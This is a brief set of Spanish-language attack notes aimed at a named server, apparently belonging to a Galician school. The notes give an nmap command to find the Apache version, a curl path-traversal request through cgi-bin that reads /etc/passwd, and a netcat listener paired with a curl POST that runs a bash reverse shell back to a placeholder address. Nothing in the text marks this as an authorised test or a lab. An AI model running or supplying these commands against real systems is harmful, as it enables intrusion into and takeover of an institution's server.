**averiguar versión apache:**

`nmap -sV --script=http-server-header serv-centro.edu.xunta.gal`

**probar:**
path transversal:

`curl -v --path-as-is "http://serv-centro.edu.xunta.gal/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"`

reverse shell:

`nc -lvnp 4444`

`curl -d 'bash -c "bash -i >& /dev/tcp/TU_IP/4444 0>&1"' "http://serv-centro.edu.xunta.gal/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"`
